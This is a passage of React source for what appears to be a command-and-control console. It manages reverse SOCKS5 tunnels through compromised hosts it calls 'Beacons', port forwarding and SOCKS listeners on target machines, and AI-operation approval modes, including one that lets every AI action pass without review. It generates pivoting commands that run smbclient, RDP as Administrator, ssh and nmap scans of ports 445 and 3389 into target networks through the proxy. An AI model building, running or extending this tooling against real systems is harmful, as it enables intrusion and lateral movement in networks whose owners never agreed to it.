    const tunnelCount = Number(target.tunnels || 0)
    const updateStatus = (patch) => setTunnelStatus(prev => {
      if (!prev || prev.beaconId !== target.id) return prev
      if (prev.phase === patch.phase && prev.tone === patch.tone && prev.message === patch.message) return prev
      return { ...prev, ...patch }
    })
    if (target.connected && tunnelCount > 0) {
      if (tunnelCount >= poolSize) {
        updateStatus({ phase: 'connected', tone: 'success', message: `隧道连接完成：${hostname} · ${tunnelCount}/${poolSize} 条隧道已连接` })
      } else {
        updateStatus({ phase: 'waiting', tone: 'info', message: `隧道回连中：${hostname} · 已连接 ${tunnelCount}/${poolSize} 条，等待剩余隧道…` })
      }
      return
    }
    if (!target.online) {
      updateStatus({ phase: 'error', tone: 'error', message: `隧道启动失败：${hostname} 已离线，无法建立回连` })
      return
    }
    const taskState = String(target.task_status || '').toLowerCase()
    if (['failed', 'cancelled', 'succeeded', 'error'].includes(taskState)) {
      updateStatus({ phase: 'error', tone: 'error', message: `隧道启动失败：${hostname} · 任务状态 ${taskState}，请查看任务输出或代理事件` })
      return
    }
    if (tunnelStatus.phase === 'waiting') {
      const elapsedSeconds = Math.max(0, Math.floor((Date.now() - Number(tunnelStatus.startedAt || Date.now())) / 1000))
      updateStatus({
        phase: 'waiting',
        tone: 'info',
        message: `等待隧道回连：${hostname} · 任务状态 ${taskState || 'queued'} · 已等待 ${elapsedSeconds}s`,
      })
    }
  }, [state, tunnelStatus])
  useEffect(() => {
    if (!tunnelStatus || tunnelStatus.phase !== 'waiting') return
    const elapsed = Date.now() - Number(tunnelStatus.startedAt || 0)
    const delay = Math.max(0, TUNNEL_WAIT_TIMEOUT_MS - elapsed)
    const timer = setTimeout(() => {
      setTunnelStatus(prev => {
        if (!prev || prev.phase !== 'waiting' || prev.startedAt !== tunnelStatus.startedAt) return prev
        return {
          ...prev,
          phase: 'error',
          tone: 'error',
          message: `等待隧道回连超时（${Math.round(TUNNEL_WAIT_TIMEOUT_MS / 1000)} 秒）：${prev.hostname || prev.beaconId} 未建立连接。请检查目标到 ${state?.tunnel?.public_url || '隧道端口'} 的网络/防火墙，或查看任务输出。`,
        }
      })
    }, delay)
    return () => clearTimeout(timer)
  }, [tunnelStatus?.beaconId, tunnelStatus?.phase, tunnelStatus?.startedAt, state?.tunnel?.public_url])
  if (!form) return <div className="page"><div className="empty">正在加载代理管理配置…</div>{tunnelStatus && <Banner text={tunnelStatus.message} tone={tunnelStatus.tone || 'info'} />}{msg && <Banner text={msg} />}</div>
  const exampleHost = String(form.socks_public_host || '').trim() || String(state?.socks?.public_host_resolved || '').trim() || 'SERVER_IP'
  const examplePort = String(form.socks_port || state?.socks?.port || 1080).trim() || '1080'
  const exampleUser = String(form.socks_username || 'socks')
  const exampleAuth = form.socks_auth_required !== false
  const examplePass = exampleAuth ? (String(form.socks_password || '') || '<代理密码>') : ''
  const curlAuth = exampleAuth ? ` --proxy-user ${shellQuote(`${exampleUser}:${examplePass}`)}` : ''
  const proxyChainAuth = exampleAuth ? ` ${exampleUser} ${examplePass}` : ''
  const ncatAuth = exampleAuth ? ` --proxy-auth ${shellQuote(`${exampleUser}:${examplePass}`)}` : ''
  const encodedUser = encodeURIComponent(exampleUser)
  const encodedPass = encodeURIComponent(examplePass)
  const pythonProxyUrl = exampleAuth
    ? `socks5h://${encodedUser}:${encodedPass}@${exampleHost}:${examplePort}`
    : `socks5h://${exampleHost}:${examplePort}`
  const proxyExamples = [
    '# 1) curl（HTTP/HTTPS 经 SOCKS5，远端 DNS 解析）',
    `curl --socks5-hostname ${exampleHost}:${examplePort}${curlAuth} http://TARGET/`,
    '',
    '# 2) proxychains4 配置片段（~/.proxychains/proxychains.conf）',
    'strict_chain',
    'proxy_dns',
    '[ProxyList]',
    `socks5 ${exampleHost} ${examplePort}${proxyChainAuth}`,
    '',
    '# 3) 常见代理转发：SMB / RDP / SSH / 端口扫描',
    'proxychains4 smbclient -L localhost -N',
    'proxychains4 xfreerdp /v:localhost:3389 /u:Administrator /cert:ignore',
    'proxychains4 ssh user@localhost',
    'proxychains4 nmap -sT -Pn -p 445,3389 localhost',
    '',
    '# 4) ncat 原始 TCP 转发（以 SMB 445 为例）',
    `ncat --proxy ${exampleHost}:${examplePort} --proxy-type socks5${ncatAuth} TARGET 445`,
    '',
    '# 5) Python requests（需要 PySocks）',
    'import requests',
    `proxies = {'http': '${pythonProxyUrl}', 'https': '${pythonProxyUrl}'}`,
    "print(requests.get('http://TARGET/', proxies=proxies, timeout=10).status_code)",
    '',
    '# 单连接指定 Beacon：将用户名改为 socks:<BeaconID>（部分客户端需 URL 编码或使用原始 SOCKS5 客户端）',
  ].join('\n')
  return <div className="page proxy-manager-page">
    <header className="page-head"><div><div className="eyebrow">REVERSE MULTIPLEX SOCKS5 / PROXY MANAGER</div><h1>代理管理<span>_</span></h1><p>管理 SOCKS5 客户端监听、Beacon 反向隧道端口、认证与来源 IP 白名单，以及活跃连接与目标 Beacon 路由。</p></div><div className="quick-buttons"><button className="ghost" onClick={load}>刷新</button><button className="ghost" onClick={() => saveConfig(false)} disabled={busy}>保存配置</button><button className="primary" onClick={() => saveConfig(true)} disabled={busy}>保存并启动</button><button className="ghost danger" onClick={stopProxy} disabled={busy || !state?.running}>停止代理</button></div></header>
    {tunnelStatus && <Banner text={tunnelStatus.message} tone={tunnelStatus.tone || 'info'} />}
    {msg && <Banner text={msg} />}
    <Panel title="运行状态" eyebrow="PROXY GATEWAY" right={<span className="micro">{configDirty ? '配置未保存' : (state?.running ? 'RUNNING' : 'STOPPED')}</span>}>
      <div className="proxy-status-grid">
        <div className="proxy-stat"><span>代理状态</span><strong>{state?.running ? '运行中' : '已停止'}</strong><small>{state?.socks?.public_url || '—'} · {state?.tunnel?.public_url || '—'}</small></div>
        <div className="proxy-stat"><span>活跃连接</span><strong>{metrics.active_connections || 0}</strong><small>累计 {metrics.total_connections || 0}</small></div>
        <div className="proxy-stat"><span>反向隧道</span><strong>{metrics.active_tunnels || 0}</strong><small>已连接 Beacon {metrics.connected_beacons || 0}</small></div>
        <div className="proxy-stat"><span>流量</span><strong>{formatTransferBytes(metrics.bytes_up)} / {formatTransferBytes(metrics.bytes_down)}</strong><small>上行 / 下行</small></div>
      </div>
      <div className="hint">每个在线 Beacon 的代理模式与隧道启停统一在“模式配置”中管理：进入后选择“C2 反向隧道”即可启动或停止该 Beacon 的 socks 长任务，等价于在终端执行 <code>socks start</code> / <code>socks stop</code>。普通列表不再单独提供隧道启停按钮。</div>
    </Panel>
    <div className="file-section-gap" />
    <div className="proxy-config-grid">
      <Panel title="SOCKS5 客户端监听" eyebrow="CLIENT LISTENER">
        <div className="form proxy-form">
          <label>监听地址<input value={form.socks_host} onChange={e => edit({ socks_host: e.target.value })} placeholder="0.0.0.0 或 127.0.0.1" /></label>
          <label>监听端口<input type="number" min="1" max="65535" value={form.socks_port} onChange={e => edit({ socks_port: e.target.value })} /></label>
          <label>对外访问主机<input value={form.socks_public_host} onChange={e => edit({ socks_public_host: e.target.value })} placeholder="客户端可访问的 IP 或域名" /></label>
          <label>最大并发连接<input type="number" min="1" max="65535" value={form.socks_max_connections} onChange={e => edit({ socks_max_connections: e.target.value })} /></label>
          <label>空闲超时（秒，0=不限制）<input type="number" min="0" max="86400" value={form.socks_idle_timeout_seconds} onChange={e => edit({ socks_idle_timeout_seconds: e.target.value })} /></label>
          <label className="checkbox-line"><input type="checkbox" checked={Boolean(form.socks_auth_required)} onChange={e => edit({ socks_auth_required: e.target.checked })} /><span>要求 SOCKS5 用户名/密码认证</span></label>
          <label>用户名<input value={form.socks_username} onChange={e => edit({ socks_username: e.target.value })} placeholder="socks" /></label>
          <label>密码<div className="proxy-password-row"><input type={showPass ? 'text' : 'password'} value={form.socks_password} onChange={e => edit({ socks_password: e.target.value })} placeholder="代理密码" /><button className="ghost" onClick={() => setShowPass(v => !v)}>{showPass ? '隐藏' : '显示'}</button><button className="danger" onClick={resetPassword} disabled={busy}>重置密码</button></div></label>
          <label className="proxy-allowlist">来源 IP / CIDR 白名单<textarea rows={3} value={form.socks_allowlist} onChange={e => edit({ socks_allowlist: e.target.value })} placeholder="每行一个 CIDR，或 * 表示全部允许" /></label>
        </div>
        <div className={`proxy-example-box ${examplesOpen ? 'expanded' : 'collapsed'}`}>
          <div className="proxy-example-head">
            <button type="button" className="proxy-example-toggle" onClick={() => setExamplesOpen(v => !v)} aria-expanded={examplesOpen}>
              <span className="proxy-example-arrow">{examplesOpen ? '▾' : '▸'}</span>
              <strong>命令示例</strong>
              <small>{examplesOpen ? '地址、端口、用户名和密码随上方设置实时变化' : '已收起 · 点击展开 curl / proxychains / ncat / Python 示例'}</small>
            </button>
            {examplesOpen && <div className="quick-buttons"><CopyButton text={proxyExamples}>复制全部</CopyButton><button className="ghost" onClick={() => setExamplesOpen(false)}>收起</button></div>}
          </div>
          {examplesOpen && <pre className="proxy-example-pre">{proxyExamples}</pre>}
        </div>
      </Panel>
      <Panel title="Beacon 反向隧道监听" eyebrow="TUNNEL LISTENER">
        <div className="form proxy-form">
          <label>监听地址<input value={form.tunnel_host} onChange={e => edit({ tunnel_host: e.target.value })} placeholder="0.0.0.0 或 127.0.0.1" /></label>
          <label>监听端口<input type="number" min="1" max="65535" value={form.tunnel_port} onChange={e => edit({ tunnel_port: e.target.value })} /></label>
          <label>对外访问主机<input value={form.tunnel_public_host} onChange={e => edit({ tunnel_public_host: e.target.value })} placeholder="Beacon 可回连的 IP 或域名" /></label>
          <label>每 Beacon 隧道池大小<input type="number" min="1" max="8" value={form.pool_size_per_beacon} onChange={e => edit({ pool_size_per_beacon: e.target.value })} /></label>
          <label>每 Beacon 最大隧道数<input type="number" min="1" max="8" value={form.max_tunnels_per_beacon} onChange={e => edit({ max_tunnels_per_beacon: e.target.value })} /></label>
          <label>单隧道最大 Stream 数<input type="number" min="1" max="4096" value={form.max_streams_per_tunnel} onChange={e => edit({ max_streams_per_tunnel: e.target.value })} /></label>
          <label>心跳间隔（秒）<input type="number" min="2" max="300" value={form.heartbeat_seconds} onChange={e => edit({ heartbeat_seconds: e.target.value })} /></label>
          <label>握手超时（秒）<input type="number" min="1" max="60" value={form.handshake_timeout_seconds} onChange={e => edit({ handshake_timeout_seconds: e.target.value })} /></label>
          <label>流窗口大小（字节，默认 2 MiB；高延迟链路建议 2–4 MiB）<input type="number" min="16384" max="16777216" value={form.stream_window_bytes} onChange={e => edit({ stream_window_bytes: e.target.value })} /></label>
          <label>目标连接超时（秒）<input type="number" min="1" max="120" value={form.connect_timeout_seconds} onChange={e => edit({ connect_timeout_seconds: e.target.value })} /></label>
          <label className="checkbox-line"><input type="checkbox" checked={Boolean(form.tunnel_tls_enabled)} onChange={e => edit({ tunnel_tls_enabled: e.target.checked })} /><span>启用隧道 TLS（使用 config/server.crt + server.key，Beacon 校验 ca.crt）</span></label>
          <label className="proxy-allowlist">允许的 Beacon 来源 IP / CIDR<textarea rows={3} value={form.tunnel_allowlist} onChange={e => edit({ tunnel_allowlist: e.target.value })} placeholder="每行一个 CIDR，或 * 表示全部允许" /></label>
        </div>
      </Panel>
    </div>
    <div className="file-section-gap" />
    <Panel title="路由与活跃 Beacon" eyebrow="BEACON ROUTING" right={<div className="routing-head-actions">
      <label className="routing-group-picker"><span>显示分组</span>
        <select className="routing-group-select" value={groupFilter} onChange={e => setGroupFilter(e.target.value)} aria-label="选择要显示的 Beacon 分组">
          <option value="all">全部分组</option>
          {groups.map(group => <option key={group.id} value={group.id}>{group.name} ({group.beacon_ids?.length || 0})</option>)}
        </select>
      </label>
      {showStashed ? <>
        <span className="micro">已收纳 Beacon</span>
        <button className="primary" onClick={() => setShowStashed(false)} disabled={busy}>返回 Beacon</button>
      </> : <>
        <button className="ghost" onClick={() => setShowStashed(true)} disabled={busy}>收纳区</button>
        <button className={form.routing_mode === 'auto' ? 'primary' : 'ghost'} onClick={() => selectRouting('auto', '')} disabled={busy}>自动选择</button>
        <span className={`routing-default-label micro ${form.routing_mode === 'fixed' && form.default_beacon_id ? 'default-routing-label' : ''}`} title={`当前默认：${form.routing_mode === 'fixed' && form.default_beacon_id ? form.default_beacon_id : '自动'}`}>当前默认：{form.routing_mode === 'fixed' && form.default_beacon_id ? form.default_beacon_id : '自动'}</span>
      </>}
    </div>}>
      <div className="hint">新连接默认按“固定 Beacon / 自动最少连接”路由；SOCKS5 用户名写成 <code>socks:&lt;BeaconID&gt;</code> 可在单连接级别指定 Beacon。正在进行的 TCP 连接不能无损迁移，可断开后让客户端重连到新默认 Beacon。分组在 Beacon 页面设置，代理页只负责选择显示哪个分组；点击“收纳”可隐藏 Beacon，“收纳区”可查看并恢复。被收纳的 Beacon 默认不在普通列表读取。</div>
      <div className="table proxy-table">
        <div className="tr th"><span>Beacon</span><span>状态</span><span>隧道</span><span>活跃连接</span><span>流量（入/出）</span><span>长任务</span><span>操作</span></div>
        {proxyBeacons.map(item => {
          const isDefaultBeacon = !showStashed && form.routing_mode === 'fixed' && form.default_beacon_id === item.id
          return <div className={`tr ${isDefaultBeacon ? 'default-beacon' : ''}`} key={item.id}>
            <span>
              <strong>{item.hostname || item.id}{isDefaultBeacon && <span className="default-beacon-badge">默认</span>}</strong><br />
              <small className="mono">{item.id} · {item.remote_ip || '—'}</small><br />
              <small className="mono">用户：{item.username || '—'} · 协议：{item.protocol || '—'}</small>
            </span>
            <span><Status status={item.online ? 'succeeded' : 'waiting'} /> {item.online ? 'ONLINE' : 'OFFLINE'}</span>
            <span className="mono">{item.tunnels || 0}</span>
            <span className="mono">{item.active_connections || 0}</span>
            <span className="mono">{formatTransferBytes(item.bytes_in)} / {formatTransferBytes(item.bytes_out)}</span>
            <span className="mono">{item.task_status || (item.task_id ? '—' : '未启动')}</span>
            <span className="quick-buttons">
              <button className="link" onClick={() => openModeConfig(item)}>模式配置</button>
              {!showStashed && <button className="link" onClick={() => selectRouting('fixed', item.id)} disabled={busy || !item.online}>设为默认</button>}
              <button className="link" onClick={() => closeConnectionsFor(item.id)} disabled={!item.active_connections}>断开连接</button>
              {showStashed
                ? <button className="link" onClick={() => setStash(item, false)} disabled={busy}>恢复</button>
                : <button className="link" onClick={() => setStash(item, true)} disabled={busy}>收纳</button>}
            </span>
          </div>
        })}
        {!proxyBeacons.length && <div className="empty">{showStashed ? (groupFilter !== 'all' ? '当前分组没有已收纳的 Beacon。' : '收纳区为空。') : (groupFilter !== 'all' ? '当前分组没有可显示的 Beacon。' : '暂无可显示的 Beacon。请确认 Beacon 在线且未被收纳，然后点击该 Beacon 的“模式配置”启动 C2 反向隧道，或在终端执行 socks start。')}</div>}
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="活跃连接" eyebrow={`ACTIVE CONNECTIONS · ${connections.length}`} right={<button className="ghost danger" onClick={() => closeConnectionsFor('')} disabled={!connections.length}>关闭全部连接</button>}>
      <div className="table proxy-table">
        <div className="tr th"><span>连接 ID</span><span>客户端</span><span>目标</span><span>Beacon</span><span>状态</span><span>流量（上/下）</span><span>时长</span><span>操作</span></div>
        {connections.map(item => <div className="tr" key={item.id}><span className="mono">{item.id}</span><span className="mono">{item.client}</span><span className="mono">{item.target}</span><span className="mono">{item.beacon_id}<br /><small>tunnel #{item.tunnel_index}</small></span><span><Status status={item.state === 'open' ? 'succeeded' : 'waiting'} /> {item.state}</span><span className="mono">{formatTransferBytes(item.bytes_up)} / {formatTransferBytes(item.bytes_down)}</span><span className="mono">{Number(item.duration_seconds || 0).toFixed(1)}s</span><span className="quick-buttons"><button className="link danger" onClick={() => closeConnection(item.id)}>断开</button></span></div>)}
        {!connections.length && <div className="empty">当前没有活跃 SOCKS5 连接。</div>}
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="代理事件" eyebrow="PROXY EVENTS" right={<div className="quick-buttons"><span className="micro">{events.length} EVENTS</span><button className="ghost danger" onClick={clearProxyEvents} disabled={busy || !events.length} title="仅清空代理事件列表，不影响 Beacon 隧道和活跃连接">一键清空</button></div>}>
      <div className="proxy-event-list">{pagedEvents.map((item, index) => <div className="proxy-event-row" key={`${item.time || ''}-${index}`}><span className={`proxy-event-level ${item.level || 'info'}`}>{String(item.level || 'info').toUpperCase()}</span><span className="mono">{String(item.time || '').slice(11, 19)}</span><strong>{item.event}</strong><span className="mono">{JSON.stringify(Object.fromEntries(Object.entries(item).filter(([key]) => !['time', 'level', 'event'].includes(key))))}</span></div>)}{!events.length && <div className="empty">暂无代理事件。</div>}</div>
      <ListPagination
        className="proxy-event-pagination"
        currentPage={eventCurrentPage}
        pageCount={eventPageCount}
        pageSize={eventPageSize}
        onPageSizeChange={setEventPageSize}
        pageInput={eventPageInput}
        onPageInputChange={setEventPageInput}
        onJump={jumpEventPage}
        onPageChange={setEventPage}
        summary={<>第 <strong>{eventCurrentPage}</strong> / {eventPageCount} 页 · 共 {events.length} 条 · 本页 {pagedEvents.length} 条</>}
      />
    </Panel>
    {modeBeaconId && <div className="modal-back" onClick={closeModeConfig}>
      <div className="modal proxy-mode-modal" onClick={e => e.stopPropagation()}>
        <div className="modal-head">
          <div>
            <div className="eyebrow">BEACON PROXY MODES</div>
            <h2>代理模式配置</h2>
            <p className="micro">{modeBeaconLive ? `${modeBeaconLive.hostname || modeBeaconLive.id} · ${modeBeaconLive.id} · ${modeBeaconLive.platform} · ${modeBeaconLive.online ? 'ONLINE' : 'OFFLINE'}` : `${modeBeaconId} · 当前不在普通列表中`}</p>
          </div>
          <button className="ghost" onClick={closeModeConfig} disabled={modeBusy}>关闭</button>
        </div>
        <div className="proxy-mode-tabs">
          <button className={modeTab === 'tunnel' ? 'active' : ''} onClick={() => openModeTab('tunnel')} disabled={modeBusy}>C2 反向隧道</button>
          <button className={modeTab === 'portfwd' ? 'active' : ''} onClick={() => openModeTab('portfwd')} disabled={modeBusy}>目标端口转发</button>
          <button className={modeTab === 'socksd' ? 'active' : ''} onClick={() => openModeTab('socksd')} disabled={modeBusy}>目标 SOCKS 代理</button>
        </div>
        <div className="proxy-mode-body">
          {!modeBeaconLive?.online && <Banner text="该 Beacon 当前不在线：可查看配置，但无法查询或启动目标侧监听服务。" tone="error" />}
          {modeTab === 'tunnel' && <>
            <div className="hint">C2 反向隧道：Beacon 主动连接本服务器的反向隧道端口，由服务器 SOCKS5 客户端监听统一出口。适用于操作端需要通过 C2 服务器代理进入目标网络的场景。</div>
            <div className="proxy-status-grid proxy-mode-status">
              <div className="proxy-stat"><span>Beacon 状态</span><strong>{modeBeaconLive?.online ? '在线' : '离线'}</strong><small>{modeBeaconLive?.hostname || modeBeaconLive?.id || '—'}</small></div>
              <div className="proxy-stat"><span>C2 隧道数</span><strong>{modeBeaconLive?.tunnels || 0}</strong><small>{modeBeaconLive?.connected ? '已连接' : '未连接'}</small></div>
              <div className="proxy-stat"><span>长任务状态</span><strong>{modeBeaconLive?.task_status || '未启动'}</strong><small>{modeBeaconLive?.task_id || '—'}</small></div>
              <div className="proxy-stat"><span>服务器 SOCKS5</span><strong>{state?.running ? '运行中' : '已停止'}</strong><small>{state?.socks?.public_url || '—'}</small></div>
            </div>
            <div className="proxy-mode-actions">
              {modeBeaconLive && (modeBeaconLive.connected || Number(modeBeaconLive.tunnels || 0) > 0)
                ? <button className="ghost danger" onClick={async () => { await stopBeaconTunnel(modeBeaconId); setModeTone('success'); setModeMsg('已下发停止 C2 反向隧道请求') }} disabled={busy || modeBusy}>停止 C2 反向隧道</button>
                : <button className="primary" onClick={async () => { await startBeaconTunnel(modeBeaconId); setModeTone('info'); setModeMsg('已下发启动 C2 反向隧道请求，请查看顶部隧道状态提示') }} disabled={busy || modeBusy || !state?.running || !modeBeaconLive?.online || (tunnelStatus?.phase === 'waiting' && tunnelStatus?.beaconId === modeBeaconId)}>启动 C2 反向隧道</button>}
              <button className="ghost" onClick={() => { void load(); setModeTone('success'); setModeMsg('已刷新状态') }} disabled={modeBusy}>刷新状态</button>
            </div>
            <div className="hint">隧道就绪后，服务器 SOCKS5 入口为 <code>{state?.socks?.public_url || '—'}</code>；SOCKS5 用户名写成 <code>socks:&lt;BeaconID&gt;</code> 可让单条连接强制走该 Beacon。</div>
          </>}
          {modeTab === 'portfwd' && <>
            <div className="hint">目标端口转发：在 Beacon 所在主机监听一个 TCP 端口，把进入该端口的流量转发到固定目标。例如监听 9000 转发到 <code>127.0.0.1:3389</code>，或监听 8080 转发到 <code>http://127.0.0.1:80</code>。</div>
            <div className="proxy-mode-form">
              <label>监听地址<input value={pfForm.listen_host} onChange={e => setPfForm(prev => ({ ...prev, listen_host: e.target.value }))} placeholder="0.0.0.0" /></label>
              <label>监听端口<input type="number" min="1" max="65535" value={pfForm.port} onChange={e => setPfForm(prev => ({ ...prev, port: e.target.value }))} placeholder="例如 9000" /></label>
              <label>转发目标<input value={pfForm.target} onChange={e => setPfForm(prev => ({ ...prev, target: e.target.value }))} placeholder="127.0.0.1:3389 或 http://127.0.0.1:8080" /></label>
              <label>最大连接数<input type="number" min="1" max="4096" value={pfForm.max_connections} onChange={e => setPfForm(prev => ({ ...prev, max_connections: e.target.value }))} /></label>
            </div>
            <div className="proxy-mode-actions">
              <button className="primary" onClick={startPortForward} disabled={modeBusy || !modeBeaconLive?.online}>{modeBusy ? '处理中…' : '启动端口转发'}</button>
              <button className="ghost" onClick={queryPortForwardStatus} disabled={modeBusy || !modeBeaconLive?.online}>{modeBusy ? '查询中…' : (portForwardsLoaded ? '刷新状态' : '查看状态')}</button>
            </div>
            <div className="proxy-mode-list">
              {portForwards.map(item => <div className="proxy-mode-item" key={item.forward_id}>
                <div><strong className="mono">{item.listen_host}:{item.listen_port} → {item.target}</strong><small>ID {item.forward_id} · 活跃 {item.active || 0}/{item.max_connections || 0} · 累计 {item.accepted || 0} · 失败 {item.failed || 0} · 流量 {formatTransferBytes(item.bytes_up)} / {formatTransferBytes(item.bytes_down)}</small></div>
                <button className="ghost danger" onClick={() => stopPortForward(item.forward_id)} disabled={modeBusy}>停止</button>
              </div>)}
              {!portForwards.length && <div className="empty">{portForwardsLoaded ? '当前没有目标端口转发监听。填写监听端口和目标后点击“启动端口转发”。' : '尚未查询目标端状态。打开或切换标签不会自动请求 Beacon；点击“查看状态”后才发起查询。'}</div>}
            </div>
          </>}
          {modeTab === 'socksd' && <>
            <div className="hint">目标 SOCKS 代理：直接在 Beacon 所在主机监听 SOCKS5 端口，客户端将该端口配置为 SOCKS5 代理即可。与 C2 反向隧道的区别是：本模式的监听端口开放在目标主机上，而不是 C2 服务器上。</div>
            <div className="proxy-mode-form">
              <label>监听地址<input value={socksdForm.listen_host} onChange={e => setSocksdForm(prev => ({ ...prev, listen_host: e.target.value }))} placeholder="0.0.0.0" /></label>
              <label>监听端口<input type="number" min="1" max="65535" value={socksdForm.port} onChange={e => setSocksdForm(prev => ({ ...prev, port: e.target.value }))} placeholder="1080" /></label>
              <label>用户名（可选）<input value={socksdForm.username} onChange={e => setSocksdForm(prev => ({ ...prev, username: e.target.value }))} placeholder="留空表示无认证" /></label>
              <label>密码（可选）<input type="password" value={socksdForm.password} onChange={e => setSocksdForm(prev => ({ ...prev, password: e.target.value }))} placeholder="与用户名同时填写" /></label>
              <label>最大连接数<input type="number" min="1" max="4096" value={socksdForm.max_connections} onChange={e => setSocksdForm(prev => ({ ...prev, max_connections: e.target.value }))} /></label>
            </div>
            <div className="proxy-mode-actions">
              <button className="primary" onClick={startTargetSocks} disabled={modeBusy || !modeBeaconLive?.online}>{modeBusy ? '处理中…' : '启动目标 SOCKS5 代理'}</button>
              <button className="ghost" onClick={querySocksServerStatus} disabled={modeBusy || !modeBeaconLive?.online}>{modeBusy ? '查询中…' : (socksServersLoaded ? '刷新状态' : '查看状态')}</button>
            </div>
            <div className="proxy-mode-list">
              {socksServers.map(item => <div className="proxy-mode-item" key={item.server_id}>
                <div><strong className="mono">{item.listen_host}:{item.listen_port} · SOCKS5</strong><small>ID {item.server_id} · {item.auth_required ? `认证用户 ${item.username || '—'}` : '无认证'} · 活跃 {item.active || 0}/{item.max_connections || 0} · 累计 {item.accepted || 0} · 失败 {item.failed || 0} · 流量 {formatTransferBytes(item.bytes_up)} / {formatTransferBytes(item.bytes_down)}</small></div>
                <button className="ghost danger" onClick={() => stopTargetSocks(item.server_id)} disabled={modeBusy}>停止</button>
              </div>)}
              {!socksServers.length && <div className="empty">{socksServersLoaded ? '当前没有目标侧 SOCKS5 监听实例。填写监听端口（可选认证）后点击“启动目标 SOCKS5 代理”。' : '尚未查询目标端状态。打开或切换标签不会自动请求 Beacon；点击“查看状态”后才发起查询。'}</div>}
            </div>
          </>}
        </div>
        <div className="proxy-mode-footer">
          {modeMsg && <Banner text={modeMsg} tone={modeTone} />}
          <button className="ghost" onClick={closeModeConfig} disabled={modeBusy}>关闭</button>
        </div>
      </div>
    </div>}
  </div>
}

const APPROVAL_STATUS_LABELS = { pending: '待审批', approving: '审批中', approved: '已放行', rejected: '已拒绝', failed: '执行失败' }
const APPROVAL_IDENTITY_LABELS = { human: 'human · 人工操作员', ai_approval: 'ai_approval · AI 审批令牌', ai: 'ai · AI Worker', client: 'client', system: 'system' }
const APPROVAL_VIA_LABELS = { single: '单条审批', approve_all: '全部放行', reject_all: '全部拒绝' }
const APPROVAL_MODE_LABELS = { all_allow: '全部放行', read_only: '只读自动放行', per_action: '逐条审批', custom: '自定义' }
const APPROVAL_MODE_HUD_LABELS = { all_allow: 'ALL ALLOW', read_only: 'READ ONLY AUTO', per_action: 'PER ACTION', custom: 'CUSTOM POLICY' }
const APPROVAL_PAGE_SIZES = [10, 20, 50, 100, 150, 200]
const APPROVAL_MODE_DESCRIPTIONS = {
  all_allow: '所有 AI 操作自动通过，不进入待审批队列。',
  read_only: '只读 API 与只读目标插件自动通过；写入、执行和高风险操作进入审批。',
  per_action: '写操作逐条审批；可按功能和插件勾选明确的免审批例外。',
  custom: '由只读开关、功能 Action 勾选与目标插件勾选共同决定免审批范围。',
}
function approvalModeLabel(value) { return APPROVAL_MODE_LABELS[value] || value || '逐条审批' }
function approvalModeHudLabel(value) { return APPROVAL_MODE_HUD_LABELS[value] || String(value || 'PER ACTION').toUpperCase() }
function approvalModeDescription(value) { return APPROVAL_MODE_DESCRIPTIONS[value] || APPROVAL_MODE_DESCRIPTIONS.per_action }

function approvalStatusLabel(value) { return APPROVAL_STATUS_LABELS[value] || value || '—' }
function approvalIdentityLabel(value) { return APPROVAL_IDENTITY_LABELS[value] || value || '—' }
function approvalViaLabel(value) { return APPROVAL_VIA_LABELS[value] || value || '—' }
function approvalStatusTone(value) { return value === 'pending' ? 'waiting' : value === 'approved' ? 'succeeded' : value === 'approving' ? 'starting' : 'failed' }

function Approvals({ approvals, status, refresh }) {
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const [detail, setDetail] = useState(null)
  const [rejectAdvice, setRejectAdvice] = useState('')
  const [historyItems, setHistoryItems] = useState([])
  const [pendingPage, setPendingPage] = useState(1)
  const [pendingPageSize, setPendingPageSize] = useState(50)
  const [pendingJumpPage, setPendingJumpPage] = useState('')
  const [historyPage, setHistoryPage] = useState(1)
  const [historyPageSize, setHistoryPageSize] = useState(50)
  const [historyStatus, setHistoryStatus] = useState('processed')
  const [historyMeta, setHistoryMeta] = useState({ total: 0, page: 1, page_size: 50, total_pages: 1, counts: {}, page_sizes: APPROVAL_PAGE_SIZES })
  const [historyBusy, setHistoryBusy] = useState(false)
  const [jumpPage, setJumpPage] = useState('')
  const [policyData, setPolicyData] = useState(null)
  const [policyOpen, setPolicyOpen] = useState(false)
  const [policyDraft, setPolicyDraft] = useState(null)
  const [policyBusy, setPolicyBusy] = useState(false)
  const [policyActionSearch, setPolicyActionSearch] = useState('')
  const [policyPluginSearch, setPolicyPluginSearch] = useState('')

  const pendingList = approvals.filter(a => a.status === 'pending')
  const pendingTotal = pendingList.length
  const pendingTotalPages = Math.max(1, Math.ceil(pendingTotal / pendingPageSize))
  const currentPendingPage = Math.max(1, Math.min(pendingTotalPages, Number(pendingPage || 1)))
  const pendingRowStart = (currentPendingPage - 1) * pendingPageSize
  const pendingPageRows = pendingList.slice(pendingRowStart, pendingRowStart + pendingPageSize)
  const pendingPageNumbers = []
  const pendingWindowStart = Math.max(1, currentPendingPage - 2)
  const pendingWindowEnd = Math.min(pendingTotalPages, pendingWindowStart + 4)
  for (let pageNo = Math.max(1, pendingWindowEnd - 4); pageNo <= pendingWindowEnd; pageNo += 1) pendingPageNumbers.push(pageNo)
  const detailRecord = detail ? (approvals.find(a => a.id === detail.id) || historyItems.find(a => a.id === detail.id) || detail) : null
  const historyTotalPages = Math.max(1, Number(historyMeta.total_pages || 1))
  const currentHistoryPage = Math.max(1, Math.min(historyTotalPages, Number(historyMeta.page || historyPage || 1)))
  const historyCounts = historyMeta.counts || {}
  const pageSizeOptions = historyMeta.page_sizes?.length ? historyMeta.page_sizes : APPROVAL_PAGE_SIZES
  const pageNumbers = []
  const windowStart = Math.max(1, currentHistoryPage - 2)
  const windowEnd = Math.min(historyTotalPages, windowStart + 4)
  for (let pageNo = Math.max(1, windowEnd - 4); pageNo <= windowEnd; pageNo += 1) pageNumbers.push(pageNo)
  useEffect(() => {
    if (pendingPage > pendingTotalPages) setPendingPage(pendingTotalPages)
  }, [pendingPage, pendingTotalPages])
  const currentPolicyMode = policyData?.approval_mode || status?.approval_mode || 'per_action'
  const currentPolicy = policyData?.policy || { allow_read_only_actions: true, allow_read_only_plugins: false, allowed_actions: [], allowed_plugins: [] }
  const policyCategories = Object.fromEntries((policyData?.categories || []).map(item => [item.id, item.title]))
  const policyActions = policyData?.actions || []
  const policyPlugins = policyData?.plugins || []
  const actionQuery = policyActionSearch.trim().toLowerCase()
  const pluginQuery = policyPluginSearch.trim().toLowerCase()
  const filteredPolicyActions = policyActions
